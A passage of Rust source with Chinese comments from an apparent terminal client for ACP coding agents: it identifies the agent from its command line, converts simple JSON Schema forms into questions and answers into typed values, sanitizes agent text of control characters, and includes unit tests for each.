        assert!(!gate_text("a\u{202e}b\u{200b}c").contains(['\u{202e}', '\u{200b}']));
    }
}

/// ACP agent 的命令行是哪一家的（与终端里的 agent 同名：`claude`、`codex`）；认不出：None。
/// 看每个参数的文件名（`npx @zed-industries/claude-code-acp` 也认得）。
fn acp_kind(argv: &[String]) -> Option<&'static str> {
    argv.iter().find_map(|a| {
        let name = a.rsplit(['/', '\\']).next().unwrap_or(a);
        if name.starts_with("claude-code-acp") || name.starts_with("claude-agent-acp") {
            Some("claude")
        } else if name.starts_with("codex-acp") {
            Some("codex")
        } else {
            None
        }
    })
}

#[cfg(test)]
mod acp_kind_tests {
    #[test]
    fn agents_are_told_apart_by_their_command() {
        let v = |a: &[&str]| a.iter().map(|s| s.to_string()).collect::<Vec<_>>();
        assert_eq!(
            super::acp_kind(&v(&["npx", "@zed-industries/claude-code-acp"])),
            Some("claude")
        );
        assert_eq!(
            super::acp_kind(&v(&["/usr/local/bin/codex-acp"])),
            Some("codex")
        );
        assert_eq!(super::acp_kind(&v(&["gemini", "--experimental-acp"])), None);
    }
}

/// 表单（受限的 JSON Schema：一层 object，字段是字符串、数、整数、是否、枚举）变成要问的字段；
/// 有看不懂的（嵌套、数组）：None。最多 20 个字段。
fn form_fields(schema: &Value) -> Option<Vec<(String, String, Field)>> {
    let props = schema["properties"].as_object()?;
    if props.len() > 20 {
        return None;
    }
    let mut out = Vec::new();
    for (key, p) in props {
        let question = one_line(p["title"].as_str().unwrap_or(key), 120);
        let choices: Option<Vec<(String, Value)>> = if let Some(one) = p["oneOf"].as_array() {
            Some(
                one.iter()
                    .map(|o| {
                        let v = o.get("const").cloned().unwrap_or(Value::Null);
                        let label = o["title"]
                            .as_str()
                            .map(str::to_string)
                            .unwrap_or_else(|| v.as_str().map_or(v.to_string(), str::to_string));
                        (one_line(&label, 80), v)
                    })
                    .collect(),
            )
        } else {
            p["enum"].as_array().map(|e| {
                e.iter()
                    .map(|v| {
                        (
                            one_line(&v.as_str().map_or(v.to_string(), str::to_string), 80),
                            v.clone(),
                        )
                    })
                    .collect()
            })
        };
        let field = match (choices, p["type"].as_str()) {
            (Some(c), _) if !c.is_empty() && c.len() <= 50 => Field::Choice(c),
            (Some(_), _) => return None,
            (None, Some("string")) => Field::Text,
            (None, Some("integer")) => Field::Int,
            (None, Some("number")) => Field::Num,
            (None, Some("boolean")) => Field::Bool,
            _ => return None,
        };
        // 标题重了的带上字段名：回答按问题找回字段，问题得各不相同。
        let question = match out.iter().any(|(_, q, _)| *q == question) {
            true => format!("{question} ({})", one_line(key, 60)),
            false => question,
        };
        out.push((key.clone(), question, field));
    }
    Some(out)
}

/// 表单的回答 → `content`：每个字段按它（各不相同的）问题找回答，没有再按字段名。
fn form_content(
    fields: &[(String, String, Field)],
    answers: &[term_proto::msg::FeedAnswer],
) -> serde_json::Map<String, Value> {
    let mut content = serde_json::Map::new();
    for (key, question, field) in fields {
        let Some(label) = answers
            .iter()
            .find(|a| a.question == *question)
            .or_else(|| answers.iter().find(|a| a.question == *key))
            .and_then(|a| a.labels.first())
        else {
            continue;
        };
        if let Some(v) = field_value(field, label) {
            content.insert(key.clone(), v);
        }
    }
    content
}

/// 用户的回答（一个字）变回这个字段的值；对不上的：None（不填这个字段）。
fn field_value(field: &Field, label: &str) -> Option<Value> {
    match field {
        Field::Choice(c) => c
            .iter()
            .find(|(l, v)| l == label || v.as_str() == Some(label))
            .map(|(_, v)| v.clone()),
        Field::Bool => match label.to_ascii_lowercase().as_str() {
            "yes" | "true" | "是" => Some(Value::Bool(true)),
            "no" | "false" | "否" => Some(Value::Bool(false)),
            _ => None,
        },
        Field::Text => Some(Value::String(label.chars().take(10_000).collect())),
        Field::Int => label.trim().parse::<i64>().ok().map(Value::from),
        Field::Num => label
            .trim()
            .parse::<f64>()
            .ok()
            .and_then(serde_json::Number::from_f64)
            .map(Value::Number),
    }
}

/// agent 给的一句话：去掉控制字符，压成一行，最多 `max` 个字。
fn one_line(s: &str, max: usize) -> String {
    s.chars()
        .map(|c| if c.is_control() { ' ' } else { c })
        .take(max)
        .collect()
}

#[cfg(test)]
mod form_tests {
    use super::{Field, field_value, form_content, form_fields};
    use serde_json::json;

    /// 两个字段标题一样：问题分得开，各答各的。
    #[test]
    fn fields_with_the_same_title_get_their_own_answers() {
        let f = form_fields(&json!({"type": "object", "properties": {
            "from": {"type": "string", "title": "Name"},
            "to": {"type": "string", "title": "Name"}
        }}))
        .unwrap();
        assert_ne!(f[0].1, f[1].1);
        let answer = |q: &str, l: &str| term_proto::msg::FeedAnswer {
            question: q.into(),
            labels: vec![l.into()],
        };
        let got = form_content(&f, &[answer(&f[0].1, "a"), answer(&f[1].1, "b")]);
        assert_eq!(json!(got), json!({"from": "a", "to": "b"}));
    }

    #[test]
    fn forms_become_questions_and_answers_become_values() {
        let f = form_fields(&json!({"type": "object", "properties": {
            "s": {"type": "string", "oneOf": [{"const": "a", "title": "A"}]},
            "e": {"type": "string", "enum": ["x", "y"]},
            "b": {"type": "boolean", "title": "OK?"},
            "n": {"type": "number"}
        }}))
        .unwrap();
        let keys: Vec<_> = f.iter().map(|x| x.0.as_str()).collect();
        // 按 agent 给的顺序问。
        assert_eq!(keys, ["s", "e", "b", "n"]);
        assert_eq!(f[2].1, "OK?");
        assert_eq!(field_value(&f[0].2, "A"), Some(json!("a")));
        assert_eq!(field_value(&f[1].2, "y"), Some(json!("y")));
        assert_eq!(field_value(&Field::Bool, "no"), Some(json!(false)));
        assert_eq!(field_value(&Field::Int, "x"), None);
        assert_eq!(field_value(&f[3].2, "2.5"), Some(json!(2.5)));
        // 嵌套的看不懂。
        assert!(form_fields(&json!({"properties": {"o": {"type": "object"}}})).is_none());
    }
}
